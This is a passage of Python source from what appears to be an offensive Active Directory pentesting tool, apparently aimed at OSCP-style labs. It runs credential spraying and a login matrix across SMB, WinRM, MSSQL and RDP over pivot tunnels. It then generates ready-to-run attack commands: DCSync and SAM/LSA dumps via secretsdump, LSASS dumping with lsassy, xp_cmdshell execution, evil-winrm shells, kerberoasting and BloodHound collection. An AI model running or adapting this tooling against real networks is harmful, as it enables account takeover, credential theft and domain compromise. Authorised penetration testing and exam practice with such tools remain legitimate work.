        # (shares + SAM + LSA) must beat an earlier non-admin cred's (shares
        # only), and a recovered nmap must beat a transient-failed one.
        if len(r.nmap_ports) > len(ex.nmap_ports):
            ex.nmap_ports = r.nmap_ports
        _enum_weight = lambda ce: sum(len(lines) for _, lines in ce)
        if _enum_weight(r.cred_enum) > _enum_weight(ex.cred_enum):
            ex.cred_enum = r.cred_enum
        if len(r.share_lines) > len(ex.share_lines):
            ex.share_lines = r.share_lines
        if len(r.anon_smb_lines) > len(ex.anon_smb_lines):
            ex.anon_smb_lines = r.anon_smb_lines
        if r.domain_users:
            ex.domain_users = sorted(set(ex.domain_users) | set(r.domain_users))
        if r.plaintext:
            ex.plaintext = list(dict.fromkeys(ex.plaintext + r.plaintext))
        if r.loot_hashes:
            ex.loot_hashes = list(dict.fromkeys(ex.loot_hashes + r.loot_hashes))
        if r.pivot_subnets:
            ex.pivot_subnets = sorted(set(ex.pivot_subnets) | set(r.pivot_subnets))

    # ── spray mode ─────────────────────────────────────────────────────
    def _apply_spray_nmap_default(self) -> None:
        """Spray default: nmap ONLY the hosts a credential landed on, and only
        the top-N ports there - a spray is about where the creds work, not a
        port census of boxes we never logged into, and a -p- sweep is what
        kills a pivot tunnel. --deep scans everything everywhere; an explicit
        --quick / --nmap-top / --ports scans every host at that depth."""
        if self.nmap and not self.deep and not self._nmap_depth_explicit:
            self.nmap_full = False
            self.nmap_top  = NMAP_SPRAY_QUICK_TOP
            self._spray_nmap_hits_only = True
            if not self.quiet:
                print_info("[*]", f"nmap: top {NMAP_SPRAY_QUICK_TOP}, only on hosts with a hit  "
                                  f"(--quick for every host, --deep for all 65535)")

    def _run_spray(self) -> int:
        """Creds-first loop: one credential per round across all targets.
        Safe against lockout — max 1 attempt per account per observation window."""

        # Reuse the one shared discovery pass (also used by calibration + the
        # lockout pre-flight) so they never disagree about which hosts are up.
        alive = list(self._live_hosts().items())
        if not alive:
            print_info("[!]", self._unreachable_msg()); return 0

        self._apply_spray_nmap_default()

        print()

        orig_creds  = self.creds
        results_map: dict[str, TargetResult] = {}

        # Spray's two bars mean different things from a normal scan: the overall
        # bar counts credential ROUNDS (users×passwords/hashes), the inner bar
        # counts IPs tried this round. Relabel them, and seed the totals before
        # the heartbeat starts so it never flashes the stale host count.
        with self._progress_lock:
            self._overall_noun = "rounds"
            self._current_noun = "ips"
            self._scan_done = 0
            self._scan_total = len(orig_creds)
            self._done = 0
            self._total = len(alive)
        self._start_heartbeat()
        for round_idx, cred in enumerate(orig_creds):
            if self._stop.is_set(): break

            # Delay between rounds
            if round_idx > 0 and self.spray_delay > 0:
                preview = (cred.secret[:2] + "***") if cred.secret else "(kerberos)"
                self._hb_pause.set()             # let the countdown own the line
                for remaining in range(self.spray_delay, 0, -1):
                    if self._stop.is_set(): break
                    sys.stderr.write(
                        f"\r\033[K  [*] next round ({cred.user}:{preview}) "
                        f"in {remaining}s ...  ")
                    sys.stderr.flush()
                    time.sleep(1)
                sys.stderr.write("\r\033[K"); sys.stderr.flush()
                self._hb_pause.clear()

            # No per-round scroll line — the single bar carries it: the rounds
            # counter ticks up and fills, and the current cred shows as the phase.
            preview = (cred.secret[:2] + "***") if cred.secret else "(kerberos)"
            self.creds = [cred]
            with self._progress_lock:
                self._scan_done = round_idx
                self._scan_total = len(orig_creds)
                self._done  = 0
                self._total = len(alive)
                self._phase = f"{cred.user}:{preview}"
                self._redraw()

            for target, open_protos in alive:
                if self._stop.is_set(): break
                # show_progress=False: the round bar + heartbeat own the status
                # line (a per-protocol bar here would clobber the round counts).
                # await_nmap=False: don't block the round on the full nmap — it
                # runs in the background and is collected after the last round.
                # do_enum=False: the credentialed enum is slow over a tunnel, so
                # defer it to the end instead of stalling the round (and the
                # policy re-check that sits behind it).
                r = self._scan_target(target, preprobed_protos=open_protos,
                                      show_progress=False, await_nmap=False, do_enum=False)
                if target not in results_map:
                    results_map[target] = r
                else:
                    self._merge_round(results_map[target], r)
                with self._progress_lock:
                    self._done += 1; self._redraw()

                # Pre-flight couldn't read the policy? Re-read it with a hit that
                # actually CAN — a domain user (any can read the domain policy) or
                # a local admin (needed for the local SAM policy). A plain local
                # user can't, so skip those rather than waste a read and give up.
                if (not self._policy_known and self._policy_attempts < 8
                        and not self._stop.is_set()):
                    cap = [x for x in r.successes
                           if x.protocol == "smb" and not x.is_guest and x.secret
                           and (not x.local_auth or x.is_admin)]
                    s = next((x for x in cap if x.is_admin), None) or (cap[0] if cap else None)
                    if s:
                        self._recheck_policy_with_cred(
                            s, r.real_ip or target, len(orig_creds) - round_idx)

            self._clear_progress()

        self.creds = orig_creds
        results = list(results_map.values())

        # nmap is the slow part, so run it as its own clearly-labelled phase
        # AFTER the fast cred spray — not blocking every round on it (which left
        # the bar sitting at 0 while host 1's full-port scan ground away). The
        # scans were submitted in the background during the rounds; collect them.
        if self.nmap and not self._stop.is_set():
            base_scope = (f"port {self.nmap_portlist}" if self.nmap_portlist
                          else "all 65535 ports" if self.nmap_full
                          else f"top {self.nmap_top} ports")
            with self._progress_lock:
                self._overall_noun = "ips"
                self._scan_done = 0
                self._scan_total = len(results)
                self._done = self._total = 0
                self._phase = f"nmap service scan · {base_scope} · this is the slow part"
                self._redraw()
            for i, r in enumerate(results, 1):
                if self._stop.is_set(): break
                hit = bool(r.successes or r.guests or r.anon_smb)
                hits_only = self._spray_nmap_hits_only
                if hits_only and not hit:
                    # no credential landed here: no scan (the pre-probe's open
                    # nxc ports are all the report shows for this host)
                    with self._progress_lock:
                        self._scan_done = i
                        self._redraw()
                    continue
                scope = f"top {self.nmap_top} ports (hit host)" if hits_only else base_scope
                with self._progress_lock:
                    self._phase = f"nmap {r.real_ip or r.target} · {scope} · this is the slow part"
                    self._redraw()
                if hits_only:
                    # a cred works here: the bounded top-N service scan, never -p-
                    try: r.nmap_ports = self._nmap_scan(r.real_ip or r.target, full=False)
                    except Exception: pass
                else:
                    fut = self._nmap_futures.get(r.target)
                    if fut is not None:
                        try: r.nmap_ports = fut.result()
                        except Exception: pass
                self._augment_ports(r)
                with self._progress_lock:
                    self._scan_done = i
                    self._redraw()
            self._clear_progress()

        # Credentialed enum, deferred from the rounds, now runs once per host
        # that got a hit — shares, logged-on users, SAM/LSA on an admin, GPP on
        # a DC. Slow over a tunnel, hence its own labelled phase at the end.
        if self.auto_enum and not self._stop.is_set():
            enrich = [r for r in results if r.successes or r.guests or r.anon_smb]
            if enrich:
                with self._progress_lock:
                    self._overall_noun = "ips"
                    self._scan_done = 0
                    self._scan_total = len(enrich)
                    self._done = self._total = 0
                    self._redraw()
                for i, r in enumerate(enrich, 1):
                    if self._stop.is_set(): break
                    with self._progress_lock:
                        self._phase = f"enum {r.real_ip or r.target} · shares / loot"
                        self._redraw()
                    self._enrich(r)
                    with self._progress_lock:
                        self._scan_done = i
                        self._redraw()
                self._clear_progress()

        self._stop_heartbeat()

        # Print results
        for r in results:
            print_target_block(r, self.extra_hash, self.verbose)
            sys.stdout.flush()
            if self.creds_file and r.successes:
                try: append_creds(self.creds_file, r)
                except OSError as exc: print_info("[!]", f"creds file error: {exc}")

        self._clear_progress()
        if len(results) > 1: self._print_summary(results)
        self._run_reuse(results)
        self._run_delegation(results)
        if self.json_out:    self._write_json(results)
        if self.script_file: self._write_script(results)
        self._print_next_steps(results)
        if not self._stop.is_set(): self._notify_done(results)
        return 130 if self._stop.is_set() else 0

    # ── host discovery pre-pass (CIDRs / large target sets) ────────────
    # ── Next-hop matrix ─────────────────────────────────────────────────
    def _secret_disp(self, cred: "Cred") -> str:
        if cred.is_kerberos:                        return "(ccache)"
        if cred.is_hash and len(cred.secret) > 14:  return cred.secret[:12] + "…"
        return cred.secret

    def _cred_flag(self, cred: "Cred") -> tuple[str, str]:
        if cred.is_kerberos: return ("-k", "")
        if cred.is_hash:     return ("-H", cred.secret)
        return ("-p", cred.secret)

    def _nxc_creds_str(self, cred: "Cred", local_auth: bool) -> str:
        parts = [f"-u {cred.user}"]
        if cred.is_kerberos: parts.append("-k")
        elif cred.is_hash:   parts.append(f"-H {cred.secret}")
        else:                parts.append(f"-p '{cred.secret}'")
        if self.domain and not local_auth: parts.append(f"-d {self.domain}")
        if local_auth:                     parts.append("--local-auth")
        return " ".join(parts)

    def _impacket_target(self, cred: "Cred", host: str) -> str:
        dom = f"{self.domain}/" if self.domain else ""
        if cred.is_kerberos:
            return f"'{dom}{cred.user}@{host}' -k -no-pass"
        if cred.is_hash:
            h = cred.secret if ":" in cred.secret else f":{cred.secret}"
            return f"'{dom}{cred.user}@{host}' -hashes {h}"
        return f"'{dom}{cred.user}:{cred.secret}@{host}'"

    _CELL_LABEL = {"admin":"ADMIN","shell":"shell","valid":"ok","no-logon":"ok*",
                   "guest":"guest","disabled":"disab","locked":"lock","expired":"expire",
                   "fail":"·","timeout":"t/o","na":"—"}

    def _fmt_cell(self, cell: "MatrixCell", w: int) -> str:
        colors = {"admin":BOLD+GREEN,"shell":BOLD+CYAN,"valid":GREEN,"no-logon":CYAN,
                  "guest":YELLOW,"disabled":MAGENTA,"locked":RED,"expired":MAGENTA,
                  "fail":DIM,"timeout":YELLOW,"na":DIM}
        label = self._CELL_LABEL.get(cell.status, cell.status)
        pad   = label.ljust(w)
        col   = colors.get(cell.status, "")
        return f"{col}{pad}{RESET}" if col else pad

    def _matrix_probe(self, host, cred, proto, local_auth):
        """One cred × host × proto × scope. Returns (MatrixCell, hostname, is_dc)."""
        cmd = self._nxc_cmd(proto, host, cred, local_auth)
        try:
            stdout, _stderr, timed = self._run_nxc_probe(cmd, self._link_tunneled(host))
        except InterruptedError:
            return MatrixCell("na"), "", False
        if timed:
            return MatrixCell("timeout"), "", False
        hostname = ""; is_dc = False; saw = False
        best = MatrixCell("na")
        for raw in stdout.split("\n"):
            marker, msg = parse_nxc_line(raw.strip())
            if not marker:
                continue
            if marker == "[*]":
                saw = True
                h = extract_hostname(msg)
                if h: hostname = h
                if looks_like_dc(msg): is_dc = True
                # the banner names the domain: keep it so the Kerberos lines in
                # NEXT STEPS carry it even when the run was started without -d
                # (impacket refuses 'user:pass' with no domain)
                d = extract_domain(msg)
                if d and not getattr(self, "_seen_domain", ""):
                    self._seen_domain = d
            elif marker == "[+]":
                _d, _u, _s, is_admin, is_guest = parse_success_message(msg)
                if is_guest:
                    st = "guest"
                elif is_admin:
                    # SMB/WMI/MSSQL "Pwn3d!" is real admin (ADMIN$ write / sysadmin).
                    # WinRM/RDP "Pwn3d!" only proves a shell — it comes from Remote
                    # Management / RDP Users, NOT local admin. Don't overstate it,
                    # or the decision loots a host the cred can't actually dump.
                    st = "admin" if proto in ("smb", "wmi", "mssql") else "shell"
                else:
                    st = "valid"
                return MatrixCell(st, "", msg), hostname, is_dc
            elif marker in ("[-]", "[!]"):
                low = msg.lower()
                if ("connection error" in low or "connection refused" in low
                        or "no route to host" in low or "unreachable" in low
                        or "timed out" in low):
                    reason = "na"
                else:
                    reason = _matrix_reason(msg)
                # Keep the most informative verdict: anything beats na, a real
                # reason beats a plain wrong-secret fail.
                if best.status == "na" or (best.status == "fail" and reason != "fail"):
                    best = MatrixCell(reason, msg, msg)
        if best.status == "na" and saw:
            best = MatrixCell("fail")   # banner answered, no login, no reason → wrong secret
        return best, hostname, is_dc

    def _matrix_columns(self):
        """Protocol columns for the matrix. Default skips LDAP (redundant with
        SMB, slow over a pivot); an explicit --protocols is honoured, LDAP and all."""
        if self.protocols == list(ALL_PROTOCOLS):
            return list(MATRIX_PROTOS)
        return [p for p in MATRIX_ALL_PROTOS if p in self.protocols]

    def _matrix_plan(self, protos):
        plan = []
        for host in self.targets:
            for ci, cred in enumerate(self.creds):
                for proto in protos:
                    if cred.is_hash     and proto not in WINDOWS_PROTOS: continue
                    if cred.is_kerberos and proto not in WINDOWS_PROTOS: continue
                    scopes = [False]
                    if proto in MATRIX_LOCAL_PROTOS and not cred.is_kerberos:
                        scopes.append(True)
                    for la in scopes:
                        plan.append((host, ci, cred, proto, la))
        return plan

    def _run_matrix(self) -> int:
        protos = self._matrix_columns()
        if not protos:
            print_info("[!]", "matrix: no usable protocols selected "
                              "(need one of smb/winrm/ldap/rdp/mssql)")
            return 1
        cred_note = (f"{self.creds[0].user}:{self._secret_disp(self.creds[0])}" if len(self.creds) == 1
                     else f"{len(self.creds)} creds")
        _title("MATRIX", f"{cred_note} · {len(self.targets)} host(s) · "
                         + " ".join(p.upper() for p in protos) + " · domain and --local-auth")
        if self._lockout_active and self.spray_delay:
            print_info("[!]", f"lockout policy in force — pacing {self.spray_delay}s between "
                              "attempts per account (--no-ad to run flat out on a no-lockout link)")

        grid: dict = {h: {} for h in self.targets}
        meta: dict = {h: {"hostname": "", "is_dc": False} for h in self.targets}
        plan  = self._matrix_plan(protos)
        total = len(plan)
        show  = sys.stdout.isatty()   # don't spam \r progress into a pipe/save file
        done  = [0]
        mlock = threading.Lock()

        def _record(host, ci, la, proto, cell, hn, isdc, cu):
            grid[host][(ci, la, proto)] = cell
            with mlock:
                if hn and not meta[host]["hostname"]: meta[host]["hostname"] = hn
                if isdc: meta[host]["is_dc"] = True
                done[0] += 1
                n = done[0]
            if show:
                sys.stdout.write(f"\r\033[K  [matrix {n}/{total}] {host} "
                                 f"{proto}/{'loc' if la else 'dom'} {cu}")
                sys.stdout.flush()

        if self._lockout_active and self.spray_delay:
            # Lockout in force: stay serial and pace one attempt per account —
            # parallel same-account tries would burn the threshold.
            last: dict = {}
            for host, ci, cred, proto, la in plan:
                if self._stop.is_set():
                    break
                wait = self.spray_delay - (time.time() - last.get(cred.user, 0.0))
                if wait > 0: time.sleep(wait)
                cell, hn, isdc = self._matrix_probe(host, cred, proto, la)
                last[cred.user] = time.time()
                _record(host, ci, la, proto, cell, hn, isdc, cred.user)
        else:
            # No lockout (the post-pivot norm): fan out across the pool the link
            # calibration already sized for this tunnel. This is the whole speed-up.
            workers = max(1, min(self.workers, total))
            with ThreadPoolExecutor(max_workers=workers) as pool:
                futs = {pool.submit(self._matrix_probe, host, cred, proto, la):
                            (host, ci, la, proto, cred.user)
                        for host, ci, cred, proto, la in plan}
                for fut in as_completed(futs):
                    if self._stop.is_set():
                        break
                    host, ci, la, proto, cu = futs[fut]
                    try:
                        cell, hn, isdc = fut.result()
                    except Exception:
                        cell, hn, isdc = MatrixCell("na"), "", False
                    _record(host, ci, la, proto, cell, hn, isdc, cu)
        if show:
            sys.stdout.write("\r\033[K"); sys.stdout.flush()

        self._print_matrix_table(grid, meta, protos)
        self._matrix_evidence(grid, meta)
        self._matrix_decision(grid, meta, protos)
        return 0

    def _print_matrix_table(self, grid, meta, protos):
        """One table for the whole matrix: a row per host x cred x scope that
        landed something, a read column saying what the row means, one line
        for everything that landed nothing. Silent hosts (no banner, no
        verdict) read as unreachable, not as a failed login."""
        colw = 8
        one_cred = len(self.creds) == 1
        creds_disp = [f"{c.user}:{self._secret_disp(c)}" for c in self.creds]
        credw = 0 if one_cred else min(34, max(10, max(len(x) for x in creds_disp)))
        namew = max([len(meta[h]["hostname"] or "") for h in self.targets] + [4])
        ipw = max(len(h) for h in self.targets)
        head = ("  " + "host".ljust(namew) + "   " + "".ljust(ipw) + "   " + "role".ljust(7)
                + ("   " + "cred".ljust(credw) if not one_cred else "")
                + "   " + "".join(p.upper().ljust(colw) for p in protos) + "  read")
        print(f"{DIM}{head}{RESET}")
        hidden = 0
        unreachable: list[str] = []
        for host in self.targets:
            m = meta[host]
            name = (m["hostname"] or "?").ljust(namew)
            role = ("DC" if m["is_dc"] else "member").ljust(7)
            if self._matrix_host_silent(grid, meta, host):
                unreachable.append(host)
                why = self._dead_reason(host, short=True) or "no answer"
                print(f"  {'?'.ljust(namew)}   {host.ljust(ipw)}   {''.ljust(7)}"
                      + ("   " + "".ljust(credw) if not one_cred else "")
                      + f"   {YELLOW}unreachable{RESET}  {DIM}{why}{RESET}")
                continue
            shown_host = False
            for ci, cred in enumerate(self.creds):
                for la in (False, True):
                    present = [(p, grid[host].get((ci, la, p))) for p in protos]
                    if la and all(c is None for _p, c in present):
                        continue
                    interesting = any(c is not None and c.status not in ("fail", "na") for _p, c in present)
                    if not interesting and not self.verbose:
                        hidden += 1
                        continue
                    cells = "".join("–".ljust(colw) if c is None else self._fmt_cell(c, colw) for _p, c in present)
                    cred_col = "" if one_cred else "   " + (creds_disp[ci][:credw] + (" (local)" if la else "")).ljust(credw)
                    if one_cred and la:
                        cred_col = ""
                    lab = (name if not shown_host else "".ljust(namew))
                    iplab = (host.ljust(ipw) if not shown_host else "".ljust(ipw))
                    rolelab = role if not shown_host else "".ljust(7)
                    read = self._row_read(present, la)
                    print(f"  {lab}   {iplab}   {rolelab}{cred_col}   {cells}  {DIM}{read}{RESET}")
                    shown_host = True
            if not shown_host:
                print(f"  {name}   {host.ljust(ipw)}   {role}" + ("   " + "".ljust(credw) if not one_cred else "")
                      + f"   {DIM}{'no login landed'}{RESET}")
        if hidden and not self.verbose:
            print(f"  {DIM}{hidden} cred x host x scope combination(s) landed nothing (-v lists them){RESET}")
        print()
        print(f"  {BOLD}{GREEN}admin{RESET} {DIM}Pwn3d! on SMB/WMI/MSSQL{RESET}    {BOLD}{CYAN}shell{RESET} {DIM}WinRM/RDP code-exec, not admin{RESET}    "
              f"{GREEN}ok{RESET} {DIM}valid login{RESET}    {CYAN}ok*{RESET} {DIM}valid, logon type denied{RESET}")
        print(f"  {DIM}·  refused      –  port not open      t/o  timeout      guest / disab / lock / expire  account state{RESET}")
        print()

    @staticmethod
    def _row_read(present, la) -> str:
        """What a row means, in words: the strongest cell plus the one extra
        fact worth saying (MSSQL accepted it; local account)."""
        st = {p: (c.status if c is not None else None) for p, c in present}
        tags = []
        if any(v == "admin" for v in st.values()):
            where = [p.upper() for p, v in st.items() if v == "admin"]
            tags.append("ADMIN via " + "/".join(where))
        elif any(v == "shell" for v in st.values()):
            where = [p.upper() for p, v in st.items() if v == "shell"]
            tags.append("shell via " + "/".join(where) + ", not admin")
        elif any(v in ("valid", "no-logon") for v in st.values()):
            tags.append("valid login")
        if st.get("mssql") in ("valid", "no-logon") and not any(v == "admin" for v in st.values()):
            tags.append("MSSQL accepts it")
        for bad in ("disabled", "locked", "expired"):
            if any(v == bad for v in st.values()):
                tags.append(f"account {bad}")
        if la:
            tags.append("local account")
        return " · ".join(tags) or "nothing landed"

    def _best_cell_on(self, host_grid, proto):
        """Strongest result on `proto`: (ci, la, cell) or None. admin > valid > no-logon."""
        order = {"admin": 3, "valid": 2, "no-logon": 1}
        best = None; best_rank = 0
        for (ci, la, p), cell in host_grid.items():
            if p != proto: continue
            rank = order.get(cell.status, 0)
            if rank > best_rank:
                best_rank = rank; best = (ci, la, cell)
        return best

    def _matrix_evidence(self, grid, meta):
        any_ev = False
        for host in self.targets:
            pick = self._best_cell_on(grid[host], "smb")
            if not pick:
                continue
            ci, la, _cell = pick
            cred = self.creds[ci]
            cmd = self._nxc_cmd("smb", host, cred, la) + ["--shares", "--loggedon-users", "--sessions"]
            try:
                stdout, _e, timed = self._run_nxc_probe(cmd, self._link_tunneled(host))
            except InterruptedError:
                return
            if timed:
                continue
            keep = []
            for raw in stdout.split("\n"):
                s = raw.rstrip()
                if not s:
                    continue
                low = s.lower()
                if "status_" in low:
                    continue
                if ("READ" in s or "WRITE" in s or "logged" in low
                        or "session" in low or "enumerated" in low):
                    keep.append(s.strip())
            if not keep:
                continue
            if not any_ev:
                _title("EVIDENCE", "free enumeration on the best login per host: shares, logged-on users, sessions")
                any_ev = True
            print_info("[*]", f"{host} as {cred.user} ({'local' if la else 'domain'}):")
            for line in keep[:14]:
                print("     " + line)
            print()

    @staticmethod
    def _matrix_host_silent(grid, meta, host) -> bool:
        """Every probe at this host came back with nothing - no banner, no
        verdict - so the host (or the link to it) is down, which is not the
        same as 'no credential works'."""
        cells = list(grid.get(host, {}).values())
        return bool(cells) and all(c.status == "na" for c in cells) and not meta[host]["hostname"]

    def _matrix_decision(self, grid, meta, protos):
        if not getattr(self, "domain", "") and getattr(self, "_seen_domain", ""):
            self.domain = self._seen_domain      # from the hosts' banners: the leads need it spelled out
        silent = [h for h in self.targets if self._matrix_host_silent(grid, meta, h)]
        if silent and len(silent) == len(self.targets):
            _title("NEXT STEPS", "strongest lead first")
            print_info("[!]", "no host answered at all - the link is down, not the credentials. "
                              "Check the VPN and the pivot (ip route, the ligolo session), then re-run.")
            for h in silent[:8]:
                why = self._dead_reason(h, short=True)
                print_info("[!]", f"  {h}: {why or 'no answer'}")
            print()
            return
        dc_host = next((h for h in self.targets if meta[h]["is_dc"]), "")
        dc_admin = host_admin = mssql_admin = shell_any = valid_dom = valid_loc = None
        for host in self.targets:
            isdc = meta[host]["is_dc"]
            for (ci, la, p), cell in grid[host].items():
                if cell.status == "admin":          # only SMB/WMI/MSSQL reach "admin"
                    if p == "mssql":
                        mssql_admin = mssql_admin or (host, ci, la, p)
                    elif isdc:
                        dc_admin = dc_admin or (host, ci, la, p)
                    else:
                        host_admin = host_admin or (host, ci, la, p)
                elif cell.status == "shell":        # WinRM/RDP code-exec, not admin
                    shell_any = shell_any or (host, ci, la, p)
                elif cell.status in ("valid", "no-logon") and p in WINDOWS_PROTOS:
                    if la: valid_loc = valid_loc or (host, ci, la, p)
                    else:  valid_dom = valid_dom or (host, ci, la, p)

        self._print_scopes(grid, meta, dc_host)
        _title("NEXT STEPS", "strongest lead first")
        any_lead = False
        n = 0

        if dc_admin:
            host, ci, la, p = dc_admin; cred = self.creds[ci]
            hn = meta[host]["hostname"] or host
            n += 1; _lead(n, f"ADMIN on the DC ({hn}) as {cred.user} over {p.upper()} — DCSync the domain, done")
            _step("dump every hash: krbtgt, Administrator, all users",
                  f"impacket-secretsdump {self._impacket_target(cred, host)} -just-dc")
            any_lead = True

        if mssql_admin:
            host, ci, la, p = mssql_admin; cred = self.creds[ci]
            hn = meta[host]["hostname"] or host
            n += 1; _lead(n, f"MSSQL sysadmin on {hn} as {cred.user} — xp_cmdshell runs as the SQL service account")
            _step("who the SQL service account is, and its privileges",
                  f"nxc mssql {host} {self._nxc_creds_str(cred, la)} -x 'whoami /priv'")
            _step("SeImpersonate → GodPotato / PrintSpoofer → SYSTEM; then dump creds and re-run --matrix")
            any_lead = True

        if host_admin:
            host, ci, la, p = host_admin; cred = self.creds[ci]
            hn = meta[host]["hostname"] or host
            n += 1; _lead(n, f"ADMIN on {hn} as {cred.user} over {p.upper()} — dump it, add everything to the ledger, re-run --matrix")
            _step("SAM and LSA secrets: cached DCC2, autologon, service account passwords",
                  f"impacket-secretsdump {self._impacket_target(cred, host)}")
            _step("LSASS: logged-on domain creds and tickets (also C:\\windows.old for an old SAM)",
                  f"nxc smb {host} {self._nxc_creds_str(cred, la)} -M lsassy")
            any_lead = True

        if shell_any:
            host, ci, la, p = shell_any; cred = self.creds[ci]
            hn = meta[host]["hostname"] or host
            _flag, val = self._cred_flag(cred)
            ewflag = "-H" if cred.is_hash else "-p"
            n += 1; _lead(n, f"Shell on {hn} as {cred.user} over {p.upper()} — a foothold, not admin: escalate there")
            _step("get on", f"evil-winrm -i {host} -u {cred.user} {ewflag} '{val}'")
            _step("SeImpersonate → GodPotato / PrintSpoofer → SYSTEM; else winPEAS, services, scheduled tasks, autologon, C:\\ for creds",
                  "whoami /priv")
            any_lead = True
        if valid_dom:
            host, ci, la, p = valid_dom; cred = self.creds[ci]
            dc = dc_host or host
            n += 1; _lead(n, f"{cred.user} is a valid domain user — roast, map the graph, read what it can read")
            skew = self._dc_skew(dc)
            ft = faketime_prefix(skew)
            if ft:
                clock = f"kerberoast · DC clock {skew:+d}s from this box: faketime carried (or dctime {dc} <cmd>) · never move the system clock"
            elif skew is not None:
                clock = f"kerberoast · DC clock within {abs(skew)}s, no faketime needed"
            else:
                clock = "kerberoast · on KRB_AP_ERR_SKEW run it under dctime <DC> <cmd>"
            dom = f"{self.domain}/" if self.domain else ""
            _f, val = self._cred_flag(cred)
            roast_cred = (f"'{dom}{cred.user}' -k" if cred.is_kerberos
                          else f"'{dom}{cred.user}:{val}'" if not cred.is_hash
                          else f"'{dom}{cred.user}' -hashes :{val}")
            _step(clock, f"{ft}impacket-GetUserSPNs {roast_cred} -dc-ip {dc} -request")
            _step("BloodHound: mark every valid user owned, run shortest-path-from-owned",
                  f"nxc ldap {dc} {self._nxc_creds_str(cred, False)} --bloodhound -c all --dns-server {dc}")
            _step("SYSVOL and the shares as this user: GPP, scripts, configs",
                  f"nxc smb {dc} {self._nxc_creds_str(cred, False)} -M spider_plus")
            any_lead = True
        if valid_loc and not (shell_any or valid_dom):
            host, ci, la, p = valid_loc; cred = self.creds[ci]
            n += 1; _lead(n, f"{cred.user} works as a LOCAL account (--local-auth) but is admin nowhere — reuse it local-auth on every host, dump where it is admin")
            any_lead = True
        if not any_lead:
            print_info("[!]", "nothing valid on the internal hosts — back to MS01 "
                              "enumeration or the standalones for more credentials.")
        print()

    def _dc_skew(self, dc: str) -> int | None:
        if dc not in self._skew_cache:
            self._skew_cache[dc] = clock_skew(dc)
        return self._skew_cache[dc]

    def _print_scopes(self, grid, meta, dc_host: str) -> None:
        """One LDAP query per domain cred that logged in anywhere: what is it
        in the domain - a plain user, a member of a privileged group, or DA?
        'valid user' and even 'Pwn3d!' on a member box never answer that;
        the DC's directory does. Direct groups only (memberOf)."""
        seen: set[int] = set()
        for host in self.targets:
            for (ci, la, p), cell in grid[host].items():
                if not la and p in WINDOWS_PROTOS and cell.status in ("valid", "no-logon", "shell", "admin"):
                    seen.add(ci)
        if not seen:
            return
        _title("SCOPE", "what each domain cred is in the directory (memberOf, adminCount, read from the DC)")
        if not dc_host:
            print_info("[!]", "no DC in the target list: add the DC's address and re-run to learn "
                              "each cred's groups (Domain Admins, Remote Management Users ...)")
            print()
            return
        for ci in sorted(seen):
            cred = self.creds[ci]
            cmd = self._nxc_cmd("ldap", dc_host, cred, False) + [
                "--query", f"(sAMAccountName={cred.user})", "memberOf adminCount"]
            try:
                stdout, _e, timed = self._run_nxc_probe(cmd, self._link_tunneled(dc_host))
            except InterruptedError:
                return
            if timed or not stdout.strip():
                print_info("[!]", f"{cred.user}: LDAP on {dc_host} did not answer the query "
                                  f"(389 filtered, or the cred cannot bind) - groups unknown")
                continue
            groups, ac = parse_scope(stdout)
            marker, text = scope_verdict(groups, ac)
            shown = ", ".join(groups[:8]) + (" ..." if len(groups) > 8 else "")
            print_info(marker, f"{cred.user}: {text}")
            if groups:
                print(f"     {DIM}groups  {shown}" + (f"   adminCount={ac}" if ac is not None else "") + f"{RESET}")
        print()

    def _discover_live(self, targets: list[str]) -> dict[str, list[str]]:
        """Fast concurrent sweep: probe each address's nxc-protocol ports once
        and keep only the hosts that answer. Lets a /24 find its handful of live
        hosts up front, then deep-scan only those — instead of grinding the full
        per-host pipeline (nmap + enum) across every address at target_workers."""
        print_info("[*]", f"host discovery — sweeping {len(targets)} addresses "
                          f"for live hosts ...")
        alive: dict[str, list[str]] = {}
        conc = min(len(targets), max(self.workers, 40))
        _pk = self._probe_kw()
        _to, _rt = _pk.get("timeout", PORT_PROBE_TIMEOUT), _pk.get("retries", 1)
        with ThreadPoolExecutor(max_workers=conc) as pool:
            futs = {pool.submit(probe_protocols, t, self.protocols, _to, _rt): t
                    for t in targets}
            done = 0
            for f in as_completed(futs):
                t = futs[f]; done += 1
                try:
                    protos = f.result()
                    if protos: alive[t] = protos
                except Exception:
                    pass
                if not self.quiet and (done % 16 == 0 or done == len(targets)):
                    sys.stderr.write(f"\r\033[K  [*] swept {done}/{len(targets)}  "
                                     f"live: {len(alive)}")
                    sys.stderr.flush()
        if not self.quiet:
            sys.stderr.write("\r\033[K"); sys.stderr.flush()
        def _key(x):
            try: return (0, int(ipaddress.ip_address(x)))
            except ValueError: return (1, 0)
        live_ips = sorted(alive, key=_key)
        shown = ", ".join(live_ips[:12]) + (" ..." if len(live_ips) > 12 else "")
        print_info("[*]", f"live hosts: {len(alive)}/{len(targets)}"
                          + (f"  ->  {shown}" if alive else ""))
        return alive

    # ── normal mode ────────────────────────────────────────────────────
    def run(self) -> int:
        # Guarantee the background nmap pool is torn down on every exit path
        # (normal, spray, exception, Ctrl-C) instead of relying on the
        # interpreter's atexit join. cancel_futures drops any queued-but-unstarted
        # scans; cancel() has already terminated the in-flight nmap procs.
        try:
            return self._run()
        finally:
            self._nmap_pool.shutdown(wait=False, cancel_futures=True)

    def _run(self) -> int:
        if not self.quiet: self._print_banner()

        # Fast dead-pivot check: if the route to the targets runs through an
        # interface that's DOWN, nothing is reachable — say exactly that and stop,
        # before wasting time probing (the usual cause is a dropped ligolo tunnel).
        if self.targets and not self.no_port_probe:
            dev, _ = _route_to(self.targets[0])
            if dev and _iface_down(dev):
                print_info("[!]", self._unreachable_msg())
                return 0

        # OSCP links (exam VPN tun0, or a ligolo pivot) have no lockout — run a
        # fast, link-calibrated spray there instead of the lockout-safe dance.
        self._tune_for_oscp_link()

        # Auto-tune concurrency to the link before anything fans out: over a
        # pivot tunnel, measure it and size workers (the lossy link / big scans).
        self._calibrate_link()

        # Decide fast-vs-safe from the real lockout policy before any auth test.
        # May flip self.spray / self.spray_delay, so it runs before the dispatch.
        self._lockout_preflight()

        if self.matrix:
            return self._run_matrix()

        if self.spray:
            return self._run_spray()

        # For a large target set (e.g. a CIDR), sweep for live hosts first and
        # deep-scan only those — the nmap+enum pipeline should run on real hosts,
        # not all 254 addresses. Small/explicit target lists skip this.
        preprobed: dict[str, list[str]] | None = None
        if (not self.no_port_probe and not self.recon_only
                and len(self.targets) > max(self.target_workers, 8)):
            preprobed = self._discover_live(self.targets)
            if not preprobed:
                print_info("[!]", self._unreachable_msg()); return 0
            self.targets = [t for t in self.targets if t in preprobed]
            print()

        results: list[TargetResult] = []
